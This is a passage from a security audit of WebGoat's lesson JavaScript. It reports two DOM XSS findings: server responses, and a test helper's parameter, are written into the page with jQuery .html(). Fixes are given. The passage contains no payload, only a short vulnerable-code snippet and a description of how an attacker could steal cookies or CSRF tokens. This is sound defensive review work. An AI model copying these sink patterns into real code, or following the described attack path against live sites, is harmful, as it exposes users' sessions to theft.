- **Explanation**: The raw `feedback`, `output`, and `data.responseText` strings returned by the assignment endpoints are inserted directly into the DOM via jQuery `.html()`, which parses and executes embedded HTML/JavaScript. Any endpoint response that reflects user-supplied data (which is the norm for attack-form endpoints, e.g. echo of submitted fields, error messages, or stored lesson state) becomes an script-injection sink: an attacker who can get malicious content into a field echoed back in `output`/`feedback` (or who induces a 403 response with attacker-controlled `responseText`) achieves JavaScript execution in the victim's session, allowing cookie/CSRF-token theft and actions within the application. The `removeSlashesFromJSON` helper only strips backslashes and provides no HTML encoding. The fix is to insert these values as text (`.text()`) or sanitize them before rendering.

### [LOW] DOM XSS sink in test helper accepting unvalidated parameter
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:216`
- **CWE**: CWE-79
- **Evidence**:
```js
/* for testing */
showTestParam: function (param) {
    this.$el.find('.lesson-content').html('test:' + param);
},
```
- **Explanation**: `showTestParam` writes its `param` argument into the lesson content area via `.html()`. If this debugging helper is reachable with any externally influenced value (e.g., invoked from console-exposed views, URL/route parameters, or leftover calls), it constitutes a DOM-based XSS sink that replaces the entire lesson content pane. Even as dead/test code, it should be removed or changed to `.text()` to eliminate the injection sink.
